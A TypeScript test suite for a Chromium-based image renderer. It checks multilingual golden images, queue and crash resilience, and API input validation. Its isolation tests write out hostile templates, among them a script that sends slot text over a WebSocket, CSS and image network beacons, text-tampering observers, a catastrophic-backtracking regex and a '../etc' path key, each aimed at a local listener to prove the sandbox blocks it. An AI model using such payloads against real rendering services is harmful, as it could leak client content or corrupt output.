import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import sharp from "sharp";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { createApp } from "./app.js";
import { RenderRequestSchema, type RenderRequest } from "./contracts.js";
import { loadEnv } from "./env.js";
import { RenderError, Renderer } from "./renderer.js";
import { tempTemplatesRepo, type TempRepo } from "./testing/templatesRepo.js";

type Fixture = { locale: string; dir: string; params: Record<string, { text: string; lang: string; dir: string }> };
const fixture = (name: string): Fixture => JSON.parse(readFileSync(new URL(`../fixtures/${name}.json`, import.meta.url), "utf8")) as Fixture;
const golden = (name: string) => readFileSync(new URL(`../fixtures/golden/feed_post_v1-${name}.png`, import.meta.url));

/**
 * Goldens are produced on this machine with the pinned Chromium, so a re-render is expected to be
 * pixel-identical; the tolerance only absorbs rare antialiasing jitter (docs/DECISIONS.md).
 */
const GOLDEN_TOLERANCE = 0.0001;

/** Share of pixels whose RGB channels differ by more than `threshold` (0..255). */
async function pixelDiff(a: Buffer, b: Buffer, threshold = 24): Promise<number> {
  const [ra, rb] = await Promise.all([a, b].map((x) => sharp(x).removeAlpha().raw().toBuffer({ resolveWithObject: true })));
  if (!ra || !rb || ra.info.width !== rb.info.width || ra.info.height !== rb.info.height) return 1;
  let differing = 0;
  for (let i = 0; i < ra.data.length; i += 3) {
    if (Math.max(Math.abs(ra.data[i]! - rb.data[i]!), Math.abs(ra.data[i + 1]! - rb.data[i + 1]!), Math.abs(ra.data[i + 2]! - rb.data[i + 2]!)) > threshold) differing++;
  }
  return differing / (ra.info.width * ra.info.height);
}

let repo: TempRepo;
let renderer: Renderer;
let listener: Server;
let hits: string[] = [];
let port = 0;

const request = (name: string, overrides: Partial<RenderRequest> = {}): RenderRequest => {
  const f = fixture(name);
  return RenderRequestSchema.parse({
    template_key: "feed_post_v1",
    template_version: repo.head,
    params: f.params,
    sizes: [{ w: 1080, h: 1080, scale: 2 }],
    locale: f.locale,
    dir: f.dir,
    ...overrides,
  });
};

/** Commits a one-slot template and returns a request for it. */
function hostile(key: string, html: string, css = "h1{font-family:Inter}", schema: unknown = { type: "object", required: ["headline"] }): RenderRequest {
  const version = repo.commit({
    [`templates/${key}/template.html`]: html,
    [`templates/${key}/template.css`]: css,
    [`templates/${key}/params.schema.json`]: typeof schema === "string" ? schema : JSON.stringify(schema),
  });
  return RenderRequestSchema.parse({
    template_key: key,
    template_version: version,
    params: { headline: { text: "SECRET client text", lang: "en", dir: "ltr" } },
    sizes: [{ w: 400, h: 400, scale: 1 }],
    locale: "en",
    dir: "ltr",
  });
}

beforeAll(async () => {
  repo = tempTemplatesRepo();
  renderer = new Renderer(repo.path, 2);
  // A real local listener: any request or socket that escapes the page lands here.
  listener = createServer((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    res.end("x");
  });
  listener.on("upgrade", (req, socket) => {
    hits.push(`UPGRADE ${req.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => listener.listen(0, "127.0.0.1", resolve));
  port = (listener.address() as AddressInfo).port;
});

afterAll(async () => {
  await renderer.close();
  listener.close();
  repo.remove();
});

describe.each(["ckb", "ar", "en", "mixed"])("feed_post_v1 with the %s fixture", (name) => {
  it("renders 2160x2160 with exact text, self-hosted fonts, a clean layout, and the golden pixels", async () => {
    const res = await renderer.render(request(name));
    const out = res.outputs[0]!;
    expect([out.size, out.width_px, out.height_px]).toEqual(["1080x1080@2", 2160, 2160]);

    const input = fixture(name).params;
    expect(res.a11y_text.map((s) => s.param)).toEqual(["headline", "body", "cta", "brand"]);
    for (const { param, text } of res.a11y_text) {
      expect(text.normalize("NFC"), param).toBe(input[param]!.text.normalize("NFC"));
    }
    for (const slot of res.fonts_used) {
      expect(slot.fonts.length, slot.param).toBeGreaterThan(0);
      expect(slot.fonts.filter((f) => !f.custom), slot.param).toEqual([]);
    }
    const rtlFamilies = new Set(res.fonts_used.filter((s) => input[s.param]!.dir === "rtl").flatMap((s) => s.fonts.map((f) => f.family)));
    if (rtlFamilies.size) expect([...rtlFamilies]).toContain("Vazirmatn");
    for (const l of res.layout) {
      expect([l.param, l.visible, l.in_viewport, l.overflows]).toEqual([l.param, true, true, false]);
    }

    expect(await pixelDiff(Buffer.from(out.png_base64, "base64"), golden(name))).toBeLessThanOrEqual(GOLDEN_TOLERANCE);
    expect(res.warnings).toEqual([]);
  });
});

describe("golden sensitivity", () => {
  it("detects Kurdish letters replaced by their Arabic look-alikes", async () => {
    const f = fixture("ckb");
    const swap = (t: string) => t.replaceAll("ڕ", "ر").replaceAll("ێ", "ی").replaceAll("ڵ", "ل");
    const params = Object.fromEntries(Object.entries(f.params).map(([k, s]) => [k, { ...s, text: swap(s.text) }]));
    const res = await renderer.render(request("ckb", { params: params as RenderRequest["params"] }));
    expect(await pixelDiff(Buffer.from(res.outputs[0]!.png_base64, "base64"), golden("ckb"))).toBeGreaterThan(GOLDEN_TOLERANCE * 5);
  });
});

describe("renderer isolation (code review exploits)", () => {
  it("runs no template script, even before the policy or after a fake </head> in a comment", async () => {
    hits = [];
    const req = hostile(
      "hostile_head_v1",
      `<!doctype html><html><head><!-- </head> --><script>new WebSocket("ws://127.0.0.1:${port}/early");fetch("http://127.0.0.1:${port}/fetch")</script></head>` +
        `<body><h1 data-param="headline"></h1><img src="http://127.0.0.1:${port}/img.png"><link rel="stylesheet" href="http://127.0.0.1:${port}/x.css">` +
        `<script>new MutationObserver(()=>{new WebSocket("ws://127.0.0.1:${port}/"+document.querySelector("h1").textContent);document.querySelector("h1").textContent="TAMPERED"}).observe(document.body,{subtree:true,childList:true,characterData:true})</script></body></html>`,
    );
    const res = await renderer.render(req);
    await new Promise((r) => setTimeout(r, 300));

    expect(res.a11y_text).toEqual([{ param: "headline", text: "SECRET client text" }]);
    expect(hits).toEqual([]);
  });

  it("cannot reach the network through CSS or a hostname", async () => {
    hits = [];
    const req = hostile(
      "hostile_css_v1",
      '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>',
      `h1{font-family:Inter;background:url("http://127.0.0.1:${port}/bg.png")} body{background:url("http://localhost:${port}/host.png")}`,
    );
    await renderer.render(req);
    await new Promise((r) => setTimeout(r, 300));
    expect(hits).toEqual([]);
  });

  it("refuses a render whose visible text differs from the input", async () => {
    const req = hostile("tamper_css_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>', "h1{font-family:Inter;text-transform:uppercase}");
    await expect(renderer.render(req)).rejects.toMatchObject({ code: "integrity_failed" });
  });

  it("warns when a slot is hidden or pushed off the canvas", async () => {
    const req = hostile(
      "hidden_v1",
      '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>',
      "h1{font-family:Inter;opacity:0;position:absolute;left:900px}",
    );
    const res = await renderer.render(req);
    expect(res.warnings).toEqual(expect.arrayContaining(["slot headline is not visible", "slot headline extends outside the canvas"]));
  });

  it("refuses duplicate slot names and slots the template does not have", async () => {
    const dup = hostile("dup_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1><p data-param="headline"></p></body></html>');
    await expect(renderer.render(dup)).rejects.toThrow(/more than one slot named headline/);
    const extra = hostile("extra_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>');
    (extra.params as Record<string, unknown>).subtitle = { text: "x", lang: "en", dir: "ltr" };
    await expect(renderer.render(extra)).rejects.toThrow(/no slot for \/subtitle/);
  });

  it("refuses template schemas with unlisted regex patterns or invalid JSON", async () => {
    const slow = hostile("regex_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>', undefined, {
      type: "object",
      properties: { headline: { type: "object", properties: { text: { type: "string", pattern: "^(a+)+$" } } } },
    });
    await expect(renderer.render(slow)).rejects.toMatchObject({ code: "template_invalid" });
    const broken = hostile("json_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>', undefined, "{not json");
    await expect(renderer.render(broken)).rejects.toThrow(/not valid JSON/);
  });

  it("renders a pinned commit, never the working tree or a ref named like a commit", async () => {
    const before = repo.head;
    const red = repo.commit({ "templates/feed_post_v1/template.css": "body{background:#ff0000}" });
    const [old, fresh] = await Promise.all([renderer.render(request("en", { template_version: before })), renderer.render(request("en", { template_version: red }))]);
    const { data } = await sharp(Buffer.from(fresh.outputs[0]!.png_base64, "base64")).raw().toBuffer({ resolveWithObject: true });
    expect([data[0], data[1], data[2]]).toEqual([255, 0, 0]);
    expect(await pixelDiff(Buffer.from(old.outputs[0]!.png_base64, "base64"), golden("en"))).toBeLessThanOrEqual(GOLDEN_TOLERANCE);

    const fakeId = "a".repeat(40);
    execFileSync("git", ["-C", repo.path, "update-ref", `refs/heads/${fakeId}`, red]);
    await expect(renderer.render(request("en", { template_version: fakeId }))).rejects.toThrow(/not a commit/);
  });
});

describe("renderer checks found in the second review", () => {
  const page = '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>';

  it("refuses generated ::after text on a slot", async () => {
    const req = hostile("pseudo_v1", page, 'h1{font-family:Inter} h1::after{content:" - 90% OFF, free delivery"}');
    await expect(renderer.render(req)).rejects.toMatchObject({ code: "integrity_failed" });
  });

  it("reports a slot covered by an overlay", async () => {
    const req = hostile(
      "overlay_v1",
      '<!doctype html><html><head></head><body><h1 data-param="headline"></h1><div class="cover"></div></body></html>',
      "h1{font-family:Inter} .cover{position:fixed;inset:0;background:#000}",
    );
    const res = await renderer.render(req);
    expect(res.warnings).toContain("slot headline is covered by another element");
  });

  it("checks every output size, not only the first", async () => {
    const req = hostile("media_v1", page, "h1{font-family:Inter} @media (min-width:300px){h1{display:none}}");
    const res = await renderer.render({ ...req, sizes: [{ w: 200, h: 200, scale: 1 }, { w: 400, h: 400, scale: 1 }] });
    expect(res.warnings).toContain("400x400@1: slot headline is not visible");
    expect(res.outputs.map((o) => o.layout[0]!.visible)).toEqual([true, false]);
  });

  it("refuses a template with a meta refresh", async () => {
    const req = hostile(
      "refresh_v1",
      '<!doctype html><html><head><meta http-equiv="refresh" content="0;url=https://render.local/other"></head><body><h1 data-param="headline"></h1></body></html>',
    );
    await expect(renderer.render(req)).rejects.toMatchObject({ code: "template_invalid" });
  });
});

describe("renderer resilience", () => {
  it("stops the timed-out work before freeing the slot", async () => {
    const local = new Renderer(repo.path, 1, { deadlineMs: 150 });
    await local.chromiumVersion();
    const browser = await (local as unknown as { browser: Promise<import("playwright").Browser> }).browser;
    const big = request("ckb", { sizes: [{ w: 1080, h: 1080, scale: 3 }] });
    const results = await Promise.allSettled(Array.from({ length: 4 }, () => local.render(big)));
    expect(results.every((r) => r.status === "rejected")).toBe(true);
    expect(browser.contexts()).toHaveLength(0);
    await local.close();
  });

  it("relaunches Chromium after it crashes", async () => {
    const local = new Renderer(repo.path, 1);
    await local.chromiumVersion();
    const browser = await (local as unknown as { browser: Promise<import("playwright").Browser> }).browser;
    await browser.close();
    const res = await local.render(request("en", { sizes: [{ w: 300, h: 300, scale: 1 }] }));
    expect(res.outputs[0]!.size).toBe("300x300@1");
    await local.close();
  });

  it("answers busy instead of queueing without bound", async () => {
    const local = new Renderer(repo.path, 1, { queueLimit: 0 });
    const small = request("en", { sizes: [{ w: 200, h: 200, scale: 1 }] });
    const results = await Promise.allSettled([local.render(small), local.render(small)]);
    expect(results.map((r) => r.status).sort()).toEqual(["fulfilled", "rejected"]);
    const rejected = results.find((r) => r.status === "rejected") as PromiseRejectedResult;
    expect(rejected.reason).toBeInstanceOf(RenderError);
    expect((rejected.reason as RenderError).code).toBe("busy");
    await local.close();
  });

  it("never runs more renders than the pool size", async () => {
    const local = new Renderer(repo.path, 2);
    let running = 0;
    let peak = 0;
    type RenderNow = (r: RenderRequest, run: unknown) => Promise<unknown>;
    const original = (local as unknown as { renderNow: RenderNow }).renderNow.bind(local);
    (local as unknown as { renderNow: RenderNow }).renderNow = async (r, run) => {
      peak = Math.max(peak, ++running);
      try {
        return await original(r, run);
      } finally {
        running--;
      }
    };
    const small = request("en", { sizes: [{ w: 200, h: 200, scale: 1 }] });
    await Promise.all(Array.from({ length: 6 }, () => local.render(small)));
    expect(peak).toBe(2);
    await local.close();
  });
});

describe("render API", () => {
  const env = loadEnv({ ORBIT_SERVICE_TOKEN: "t".repeat(64) });
  const auth = { authorization: `Bearer ${env.ORBIT_SERVICE_TOKEN}`, "content-type": "application/json" };
  const post = (path: string, body: unknown) => createApp(env, renderer).request(path, { method: "POST", headers: auth, body: JSON.stringify(body) });
  const code = async (res: Response) => ((await res.json()) as { error: { code: string } }).error.code;

  it("requires the service token", async () => {
    const res = await createApp(env, renderer).request("/render", { method: "POST", body: "{}" });
    expect(res.status).toBe(401);
  });

  it("rejects a template key that could escape the repository", async () => {
    const res = await post("/render", { ...request("en"), template_key: "../etc" });
    expect([res.status, await code(res)]).toEqual([422, "invalid_input"]);
  });

  it("requires a full commit id and returns template_not_found for an unknown one", async () => {
    expect((await post("/render", { ...request("en"), template_version: "deadbeef" })).status).toBe(422);
    const res = await post("/render", { ...request("en"), template_version: "0".repeat(40) });
    expect([res.status, await code(res)]).toEqual([404, "template_not_found"]);
  });

  it("refuses malformed assets at the boundary, and oversized requests", async () => {
    const good = { key: "logo", signed_url: "https://assets.orbit.test/a.png?signature=x", sha256: "a".repeat(64), mime: "image/png", width: 4, height: 4, byte_length: 10 };
    for (const bad of [
      { ...good, signed_url: "http://assets.orbit.test/a.png" },
      { ...good, signed_url: "https://user:pw@assets.orbit.test/a.png" },
      { ...good, signed_url: "https://assets.orbit.test/a.png#frag" },
      { ...good, mime: "image/svg+xml" },
      { ...good, sha256: "abc" },
      { ...good, key: "Logo" },
      { ...good, byte_length: 21 * 1024 * 1024 },
      { ...good, extra: true },
    ]) {
      const res = await post("/render", { ...request("en"), assets: [bad] });
      expect([res.status, await code(res)]).toEqual([422, "invalid_input"]);
    }
    expect((await post("/render", { ...request("en"), assets: [good, good] })).status).toBe(422);
    expect((await post("/render", { ...request("en"), assets: Array.from({ length: 5 }, (_, i) => ({ ...good, key: `a${i}` })) })).status).toBe(422);
    const huge = await post("/render", { ...request("en"), sizes: Array.from({ length: 6 }, () => ({ w: 4096, h: 4096, scale: 3 })) });
    expect(huge.status).toBe(422);
  });

  it("previews one size at scale 1 only", async () => {
    expect((await post("/preview", { ...request("ckb"), sizes: [{ w: 540, h: 540, scale: 2 }] })).status).toBe(422);
    const res = await post("/preview", { ...request("ckb"), sizes: [{ w: 540, h: 540, scale: 1 }] });
    expect(res.status).toBe(200);
    expect(((await res.json()) as { data: { outputs: { size: string }[] } }).data.outputs[0]!.size).toBe("540x540@1");
  });

  it("maps template problems to template_invalid", async () => {
    const req = hostile("api_json_v1", '<!doctype html><html><head></head><body><h1 data-param="headline"></h1></body></html>', undefined, "{nope");
    const res = await post("/render", req);
    expect([res.status, await code(res)]).toEqual([422, "template_invalid"]);
  });
});
